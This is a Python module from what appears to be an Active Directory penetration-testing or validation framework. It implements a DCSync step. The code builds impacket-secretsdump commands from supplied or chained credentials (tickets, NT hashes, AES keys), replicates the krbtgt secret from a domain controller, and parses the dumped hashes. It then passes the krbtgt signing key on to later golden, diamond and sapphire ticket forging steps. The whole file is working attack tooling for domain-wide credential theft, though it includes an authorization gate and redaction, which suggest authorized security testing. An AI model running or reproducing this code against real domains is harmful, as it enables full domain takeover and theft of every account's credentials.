"""DCSync terminal module (``b1``) validation executor -- FULL (N1), synchronous.

The reusable, NON-mutating Domain-Admin terminal the chaining engine (C) invokes
once a front has produced replication-capable credentials: with replication
rights (held only by a DA-equivalent), DRSUAPI-replicate the krbtgt secret from
the DC -- success IS Domain Admin (research 1).

    impacket-secretsdump -just-dc-user krbtgt -dc-ip <dc> <auth>@<dc_host>
    terminal ok  <=> the krbtgt replication marker is seen

The operator/credential context (``-k`` ticket, NT hash, or password) comes from
``ctx.config`` -- the DA-equivalent context the chaining engine supplies. This is
a replication READ: ``mutating=False``, no rollback. ``verified_recipe=True``
(deterministic read).

Secrets rule: recovered hashes are held only in engine-only artifact keys,
never in the receipt; the proof
token is over public parts only (``DCSYNC``, domain, dc, ``krbtgt_replicated``).

Scoring identity (the operator-supplied proof-truth facet): DCSYNC keys on
``{host_id}`` -- ``target_identity`` resolves the (overridable) ``dc_host``
through ``config.host_aliases`` (for operator-supplied DCs).

Capability-state metadata (toward C): ``pre={DC_TGT, DA_CREDS}`` (either state
satisfies it -- a DC-context TGT from a front, OR pre-supplied DA creds),
``eff={KRBTGT, S_DA}``. Review H5: a DCSYNC receipt ALONE proves only "DA given
replication creds"; C may NOT hand this module pre-supplied ``DA_CREDS`` and call
it an escalation -- the DA claim is the composed front+DCSYNC receipt pair.

The terminal requires a complete krbtgt:<rid>:<lm>:<nt>::: replication line.
Banners and summaries are insufficient; the match is presence-only.
"""
from __future__ import annotations

import re
from pathlib import Path
from typing import Any

from ..recommend import ParamSpec, ParamValue, values
from .. import proof
from .. import states
from .. import netresolve
from .base import (ValidationExecutor, ExecutorContext, StepRecord, RunResult,
                   redact_argv, Capability, CAP_AES_KEY, CAP_NT_HASH, SecretReveal)
from .coercion import _short_name


# Only a complete krbtgt NT-hash replication record from this invocation counts.
# Banners, other accounts and Kerberos-key summaries prove no krbtgt replication.
_RE_DCSYNC_KRBTGT = re.compile(
    r"^\s*(?:[^\s:]+[\\/])?krbtgt:\d+:[0-9a-f]{32}:[0-9a-f]{32}:::\s*$",
    re.I | re.M)

# T4b composition: the krbtgt SIGNING KEY, extracted to thread in-memory to a
# downstream forging edge (GOLDEN/DIAMOND/SAPPHIRE). AES256 is preferred (what the
# forge proofs use); the NT hash is the fallback. These values are SECRET and are
# never serialized into any receipt /
# ChainReport -- they ride a CAP_AES_KEY / CAP_NT_HASH capability the engine keeps
# in-memory only (``base._SECRET_CHANNELS``), exactly like a shadow-creds/relay key.
_RE_KRBTGT_AES256 = re.compile(
    r"(?:^|\n)\s*(?:[^\s:]+[\\/])?krbtgt:aes256-cts-hmac-sha1-96:([0-9a-f]{64})\b", re.I)
_RE_KRBTGT_NT = re.compile(
    r"(?:^|\n)\s*(?:[^\s:]+[\\/])?krbtgt:\d+:[0-9a-f]{32}:([0-9a-f]{32}):::", re.I)

# Capture every complete NT/AES record the invocation returned, including data
# recovered before an eventual failed proof. Runtime only, never raw tool output.
_RE_DUMP_NT = re.compile(
    r"^\s*([^\s:]+):\d+:[0-9a-f]{32}:([0-9a-f]{32}):::\s*$", re.I | re.M)
_RE_DUMP_AES = re.compile(
    r"^\s*([^\s:]+):(aes(?:128|256)-cts-hmac-sha1-96):([0-9a-f]+)\s*$", re.I | re.M)


def _extract_krbtgt_signing_key(output: str) -> tuple:
    """The krbtgt signing key + kind from a DCSync dump, for IN-MEMORY threading
    only. AES256 wins (``'aes'``); else the NT hash (``'nt'``). ``(None, None)``
    when neither is present. The caller gates capability production on the
    composed path; live reveal capture is independent of capability production."""
    m = _RE_KRBTGT_AES256.search(output or "")
    if m:
        return m.group(1).lower(), "aes"
    m = _RE_KRBTGT_NT.search(output or "")
    if m:
        return m.group(1).lower(), "nt"
    return None, None


def _krbtgt_target(cfg) -> str:
    """The krbtgt principal, NetBIOS-domain-qualified so DRSUAPI name translation is
    unambiguous in a MULTI-DOMAIN forest: a bare ``krbtgt`` raises
    ``ERROR_DS_NAME_ERROR_NOT_UNIQUE`` through the GC (impacket itself tells you to
    use the NetBIOS form). Harmless in a single domain, so it is always used.
    NetBIOS defaults to the FQDN's first label (the usual case); override via
    ``cfg.netbios_domain`` on the rare domain whose NetBIOS name differs. Delegates
    to the canonical :func:`netresolve.gc_qualify` (G3)."""
    return netresolve.gc_qualify(cfg, "krbtgt")


def _impacket_hash_pair(value: str) -> str:
    """Impacket requires LM:NT, including the colon for an NT-only hash."""
    return value if ":" in value else ":" + value


class DCSyncExecutor(ValidationExecutor):
    recovers_credentials = True
    technique = "DCSYNC"
    technique_class = "dcsync"
    terminal_kind = "replication_dump"
    mutating = False
    verified_recipe = True
    # Capability-state metadata (toward C): either a DC-context TGT (from a front)
    # OR pre-supplied DA creds satisfies it; it establishes krbtgt + DA control.
    pre = frozenset({states.DC_TGT, states.DA_CREDS})
    eff = frozenset({states.KRBTGT, states.S_DA})
    recipe_ref = ("N1 DCSYNC (b1) = impacket-secretsdump -just-dc-user krbtgt "
                  "<ctx creds/hash/-k>@<dc_host> ; terminal = krbtgt replicated "
                  "(read-only, no rollback; the reusable DA terminal C composes)")

    # ---------------------------------------------------------------- params
    def param_specs(self, ctx: ExecutorContext, finding) -> list[ParamSpec]:
        dc_host = finding.host or (finding.entity or {}).get("host") or ctx.config.dc_ip
        return [
            ParamSpec(
                name="dc_host", kind="target_host",
                description="The DC to DRSUAPI-replicate the krbtgt secret from. Use "
                            "its hostname.",
                recommended=dc_host,
                rationale="The host of the aranum DC finding (else the configured DC).",
            ),
        ]

    def target_identity(self, ctx, finding, params: dict[str, ParamValue]) -> dict[str, Any]:
        # DCSYNC facet keys on {host_id}: resolve the (overridable) DC host.
        dc_host = (params["dc_host"].value if "dc_host" in params else None) \
            or finding.host or ctx.config.dc_ip
        return ctx.config.resolve_target_identity(dc_host)

    def steps_preview(self, ctx, finding, params) -> list[str]:
        v = values(params)
        return [
            f"impacket-secretsdump -just-dc-user {_krbtgt_target(ctx.config)} "
            f"-dc-ip {ctx.config.dc_ip} <ctx creds/hash/-k>@{v['dc_host']}  "
            "(DCSync; replication_dump, read-only)",
        ]

    # ---------------------------------------------------------------- auth argv
    def _secretsdump_argv(self, cfg, dc_host: str,
                          input_caps: dict | None = None,
                          *, all_domain: bool = False) -> list[str]:
        """Build the secretsdump DCSync argv.

        **Composed (review B1):** a THREADED credential from an upstream front
        takes precedence over ``cfg`` -- this is what makes ``a1+b1`` real.
        ``input_caps`` (populated by the engine on this edge's context) may carry:
          * ``ccache``   -- a captured TGT. The engine also sets ``KRB5CCNAME`` in
            ``ctx.env``; here we authenticate with ``-k -no-pass`` AS the front's
            ``principal`` (e.g. ``<dc-account>$``), NOT the operator user -- without this
            the DCSync would ignore the ccache and auth as the wrong identity.
          * ``nt_hash`` / ``aes_key`` -- a recovered key for ``principal``
            (shadow-creds / relay). Rides ``-hashes`` / ``-aesKey`` so
            :func:`redact_argv` masks it; the engine keeps it in-memory only.

        **Standalone:** credential mode follows ``cfg`` exactly as before (NT hash,
        AES key, password, else ``-k -no-pass``). Secrets ride ``-hashes`` / the
        ``:pass`` target so :func:`redact_argv` masks them.
        """
        caps = input_caps or {}
        selector = ["-just-dc"] if all_domain else ["-just-dc-user", _krbtgt_target(cfg)]
        argv = ["impacket-secretsdump", *selector, "-dc-ip", cfg.dc_ip]
        threaded_principal = caps.get("principal")
        if caps.get("ccache"):               # composed: auth as the front's principal via KRB5CCNAME
            user = threaded_principal or cfg.username or ""
            argv += ["-k", "-no-pass"]
            argv.append(f"{cfg.domain}/{user}@{dc_host}")
            return argv
        if caps.get("nt_hash"):              # composed: recovered NT hash for a principal
            user = threaded_principal or cfg.username or ""
            argv += ["-hashes", _impacket_hash_pair(caps["nt_hash"])]
            argv.append(f"{cfg.domain}/{user}@{dc_host}")
            return argv
        if caps.get("aes_key"):              # composed: recovered AES key for a principal
            user = threaded_principal or cfg.username or ""
            argv += ["-aesKey", caps["aes_key"], "-k"]
            argv.append(f"{cfg.domain}/{user}@{dc_host}")
            return argv
        # standalone: operator-supplied credential mode (unchanged).
        user = cfg.username or ""
        if cfg.nt_hash:
            argv += ["-hashes", _impacket_hash_pair(cfg.nt_hash)]
            target = f"{cfg.domain}/{user}@{dc_host}"
        elif cfg.aes_key:
            argv += ["-aesKey", cfg.aes_key, "-k"]
            target = f"{cfg.domain}/{user}@{dc_host}"
        elif cfg.password is not None:
            target = f"{cfg.domain}/{user}:{cfg.password}@{dc_host}"
        else:
            argv += ["-k", "-no-pass"]
            target = f"{cfg.domain}/{user}@{dc_host}"
        argv.append(target)
        return argv

    # ---------------------------------------------------------------- execute
    def execute(self, ctx: ExecutorContext, finding, params: dict[str, ParamValue]) -> dict:
        cfg = ctx.config
        v = values(params)
        dc_host = v["dc_host"]
        out_dir = Path(ctx.output_dir)
        out_dir.mkdir(parents=True, exist_ok=True)

        # Private recovery channel, populated before any downstream proof/cleanup.
        artifact = {"_reveal": []}
        ctx._pending_reveal_artifact = artifact

        def finish(*args):
            artifact.update(self._artifact(*args))
            return artifact

        steps: list[StepRecord] = []
        errors: list[str] = []
        gate = {"classifier": "not_required", "op": None}
        mutation = {"applied": False,
                    "rollback": {"performed": False, "method": None, "verified": False}}

        def record(name, argv, res, ok, note=""):
            steps.append(StepRecord(name=name, ok=ok, argv_display=redact_argv(argv),
                                    returncode=res.returncode if res else None, note=note))

        # Gate the replication read (sensitive, though non-mutating).
        verdict = ctx.authorizer.authorize("dcsync", {"dc_host": dc_host})
        if verdict == "denied":
            gate["classifier"] = "denied"
            gate["op"] = "dcsync"
            errors.append("gate_denied:dcsync")
            return finish(steps, gate, mutation, None, False, errors)
        if verdict == "approved":
            gate["classifier"] = "approved"
            gate["op"] = "dcsync"

        # Resolve the REAL NetBIOS domain name (rpcclient lsaquery main, retried;
        # querydominfo/lookupsid backups; heuristic fallback) so the krbtgt
        # GC-qualification below uses the authoritative name instead of the
        # FQDN-first-label guess (which can differ, breaking multi-domain DRSUAPI).
        # Best-effort + public: the credentialed probe argv is NOT recorded; only
        # the resolved short name + method (public) are noted.
        nb, nb_method, _ = netresolve.ensure_netbios(cfg, ctx.runner)
        record("resolve_netbios", [], None, True, note=f"NetBIOS={nb} via {nb_method}")

        # DCSync: only the public replication predicate enters the receipt.
        # Composed: thread the front's credential (input_caps) + its KRB5CCNAME
        # (ctx.env) so this DCSync authenticates with what the front produced (B1).
        dcsync_argv = self._secretsdump_argv(cfg, dc_host, ctx.input_caps)
        run_env = dict(ctx.env) if ctx.env else None
        res = ctx.runner.run(dcsync_argv, env=run_env,
                             timeout=cfg.tool_timeout_s, cwd=str(out_dir))
        combined = (res.stdout or "") + "\n" + (res.stderr or "")
        artifact["_reveal"].extend(
            SecretReveal(self.technique, "nt_hash", principal, key)
            for principal, key in _RE_DUMP_NT.findall(combined))
        artifact["_reveal"].extend(
            SecretReveal(self.technique, "aes_key", principal, key)
            for principal, algorithm, key in _RE_DUMP_AES.findall(combined)
            if len(key) == (64 if "256" in algorithm else 32))
        dcsync_ok = bool(res.returncode == 0 and not res.error and not res.timed_out
                         and _RE_DCSYNC_KRBTGT.search(combined))
        record("dcsync", dcsync_argv, res, dcsync_ok,
               note="krbtgt replicated" if dcsync_ok else "no replication data")
        if not dcsync_ok:
            errors.append("dcsync_failed")
            return finish(steps, gate, mutation, None, False, errors)

        # The legacy signing-key state remains composed-only. Universal
        # credentials use the recovery captures above on both branches.
        signing_key = signing_kind = None
        if getattr(ctx, "composed", False):
            signing_key, signing_kind = _extract_krbtgt_signing_key(combined)

        terminal_fact = proof.build_terminal_fact(
            self.terminal_kind, ok=True,
            predicate=(f"DRSUAPI-replicated the krbtgt secret from {dc_host} via DCSync "
                       "(success is Domain Admin)"),
            proof_token=proof.proof_token("DCSYNC", cfg.domain, dc_host, "krbtgt_replicated"),
            extra={"dc": _short_name(dc_host), "replicated_object": "krbtgt"})
        finish(steps, gate, mutation, terminal_fact, True, errors)
        if signing_key:
            artifact["_krbtgt_signing_key"] = signing_key    # engine-only; dropped by _receipt_from
            artifact["_krbtgt_signing_kind"] = signing_kind
        return artifact

    def revealed_secrets(self, artifact: dict) -> list[SecretReveal]:
        return list(artifact.get("_reveal", []))

    def produced(self, ctx, finding, params, artifact) -> list:
        """Universal credentials plus the legacy composed KRBTGT signing state.

        Only that signing state requires a completed composed proof; credentials
        use the recovery captures regardless of the later proof outcome.
        """
        credentials = super().produced(ctx, finding, params, artifact)
        key = artifact.get("_krbtgt_signing_key")
        if not artifact.get("complete") or not key:
            return credentials
        channel = CAP_AES_KEY if artifact.get("_krbtgt_signing_kind") == "aes" else CAP_NT_HASH
        return [Capability(state=states.KRBTGT, channel=channel, value=key, principal="krbtgt")] + credentials

    @staticmethod
    def _artifact(steps, gate, mutation, terminal_fact, complete, errors) -> dict:
        return {"steps": [s.as_step() for s in steps], "gate": gate,
                "mutation": mutation, "terminal_fact": terminal_fact,
                "complete": complete, "errors": errors}
